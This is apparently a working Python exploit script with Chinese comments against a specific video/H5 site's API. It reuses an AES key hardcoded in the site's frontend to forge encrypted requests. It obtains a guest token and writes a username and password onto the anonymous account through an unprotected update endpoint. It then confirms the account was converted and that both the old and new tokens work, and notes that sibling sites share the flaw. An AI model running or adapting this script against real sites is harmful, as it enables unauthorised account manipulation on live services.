#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
验证「匿名游客可无原密码自助写入登录凭据，并转成注册账号」

  入口: POST /p/api/v1/user/info/update   (Go 结构体 ReqUserUpdateInfo，凭据字段直写库)
  辅助: POST /api/v2/auth/login/guest      (免费游客 JWT)
        POST /p/api/v1/user/info          (基线/回读判据)
        POST /api/v2/auth/login/password  (负基线 + 凭据是否被采信)

前置协议（x-yes-2）:
  body = base64(AES-128-ECB(JSON))，Content-Type: application/x-yes-2，
  JSON 必含 time(ms)/deviceId/siteId，令牌走 sessionId 请求头，H5 UA。
  AES key 硬编码在前端 bundle —— 换站必须重新从前端取，本例仅适用于同族站点。

成立判据（缺一不可）:
  step2 基线 regUser=0 且 userName 为空  -> 确实是匿名游客
  step3 update 只带 userName+password -> code 0 success
  step4 回读 userName 已写入 且 regUser 变 1
  step5 错口令 -> 1040400「账号已存在，密码错误」
  step6 对口令 -> code 0 拿到新 JWT，且旧 token 仍 code 0（双持，不顶号）

常见失败: 1040000 协议/字段错 | 1040001 用户名被占 | 1040400 口令错 |
          404 -> 路径写成 v2（只有 v1） | 权益字段 vip/money 赋值 code 0 但不生效属正常
"""
import argparse
import base64
import json
import secrets
import sys
import time

import requests
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

KEY = b"RZM15kr$Oh=IxG#o"   # AES-128-ECB，前端硬编码；换站重新取
BLOCK = 16
UA = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 "
      "(KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1")


def _pkcs7(b):
    n = BLOCK - len(b) % BLOCK
    return b + bytes([n]) * n


def enc(obj):
    raw = json.dumps(obj, separators=(",", ":")).encode()
    c = Cipher(algorithms.AES(KEY), modes.ECB()).encryptor()
    return base64.b64encode(c.update(_pkcs7(raw)) + c.finalize()).decode()


def dec(b64):
    d = Cipher(algorithms.AES(KEY), modes.ECB()).decryptor()
    raw = d.update(base64.b64decode(b64)) + d.finalize()
    return json.loads(raw[:-raw[-1]].decode())


def dec_maybe(v):
    if isinstance(v, str) and v and len(v) % 4 == 0:
        try:
            return dec(v)
        except Exception:
            return v
    return v


def mk_session(base, token=None):
    s = requests.Session()
    s.headers.update({
        "User-Agent": UA,
        "Content-Type": "application/x-yes-2",
        "platform": "web h5",
        "Origin": base.rstrip("/"),
        "Referer": base.rstrip("/") + "/",
    })
    if token:
        s.headers["sessionId"] = token
    return s


def base_body(site_id, device_id, **extra):
    b = {"siteId": site_id, "deviceId": device_id, "time": int(time.time() * 1000)}
    b.update(extra)
    return enc(b)


def guest_login(s, base, site_id, device_id):
    r = s.post(base.rstrip("/") + "/api/v2/auth/login/guest",
               data=base_body(site_id, device_id, official_type=1), timeout=20)
    j = r.json()
    print(f"[1 guest ] HTTP {r.status_code} code={j.get('code')} msg={j.get('msg')}")
    d = dec_maybe(j.get("data"))
    tok = d.get("sessionId") if isinstance(d, dict) else None
    if not tok:
        sys.exit("[!] 没拿到 sessionId：查 Content-Type/base64/AES key/siteId/deviceId/time")
    return tok


def info(s, base, site_id, device_id, token):
    r = s.post(base.rstrip("/") + "/p/api/v1/user/info",
               data=base_body(site_id, device_id),
               headers={"sessionId": token}, timeout=20)
    j = r.json()
    d = dec_maybe(j.get("data"))
    d = d if isinstance(d, dict) else {}
    print(f"[   info ] code={j.get('code')} msg={j.get('msg')} "
          f"id={d.get('id')} userName={d.get('userName')!r} regUser={d.get('regUser')} "
          f"vip={d.get('vip')}")
    return j, d


def update(s, base, site_id, device_id, token, **fields):
    r = s.post(base.rstrip("/") + "/p/api/v1/user/info/update",
               data=base_body(site_id, device_id, **fields),
               headers={"sessionId": token}, timeout=20)
    print(f"[3 update] HTTP {r.status_code} {r.text[:200]}")
    return r.json()


def login_pwd(base, site_id, device_id, user, pwd):
    s = mk_session(base)
    r = s.post(base.rstrip("/") + "/api/v2/auth/login/password",
               data=base_body(site_id, device_id,
                              userName=user, password=pwd), timeout=20)
    j = r.json()
    print(f"[   login] user={user} pwd={pwd!r} -> code={j.get('code')} msg={j.get('msg')}")
    d = dec_maybe(j.get("data"))
    tok = d.get("sessionId") if isinstance(d, dict) else None
    if tok:
        p = tok.split(".")[1]
        p += "=" * (-len(p) % 4)
        print(f"[   login] payload={json.loads(base64.urlsafe_b64decode(p))}")
    return j, tok


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="API 域名，如 https://n521h5aiv2.yunipinpai.xyz")
    ap.add_argument("--site-id", type=int, default=420022)
    ap.add_argument("--device-id", default=secrets.token_hex(16))
    ap.add_argument("--token", help="已有游客 JWT；缺省则现场申请")
    ap.add_argument("--username", default="probe_" + secrets.token_hex(3))
    ap.add_argument("--password", default="Passw0rd!" + secrets.token_hex(2))
    ap.add_argument("--check", action="store_true", help="只跑 info 判据，不写库")
    a = ap.parse_args()

    s = mk_session(a.base, a.token)
    old = a.token or guest_login(s, a.base, a.site_id, a.device_id)
    s.headers["sessionId"] = old           # 统一带上，后续请求用默认头
    print(f"[2 base  ] username={a.username} password={a.password}")
    j0, d0 = info(s, a.base, a.site_id, a.device_id, old)
    if j0.get("code") != 0:
        sys.exit("[!] 基线读不到：token 无效或协议不对")
    if d0.get("regUser") != 0 or d0.get("userName"):
        print("[!] 注意：该账号已是注册态，写入会覆盖现有用户名/口令")
    if a.check:
        return

    ju = update(s, a.base, a.site_id, a.device_id, old,
                userName=a.username, password=a.password)
    if ju.get("code") != 0:
        sys.exit(f"[!] 写入失败 code={ju.get('code')} msg={ju.get('msg')}"
                 "（1040001=用户名被占，换名重试；1040000=协议错）")

    _, d2 = info(s, a.base, a.site_id, a.device_id, old)
    if d2.get("regUser") != 1 or d2.get("userName") != a.username:
        print("[!] 未确认转正/落库，判据不成立")

    print("[5 负基线] 应返回 1040400 账号已存在密码错误")
    login_pwd(a.base, a.site_id, secrets.token_hex(16), a.username, "WrongPass!")
    print("[6 正基线] 应 code 0 换发新 JWT")
    jl, new = login_pwd(a.base, a.site_id, secrets.token_hex(16), a.username, a.password)
    jold, _ = info(s, a.base, a.site_id, a.device_id, old)
    print(f"\n[结果] 凭据被采信={jl.get('code') == 0} 新token={'有' if new else '无'} "
          f"旧token仍可用={jold.get('code') == 0}  => 双持")
    print(f"[凭据] {a.username} / {a.password}  (siteId={a.site_id})")


if __name__ == "__main__":
    main()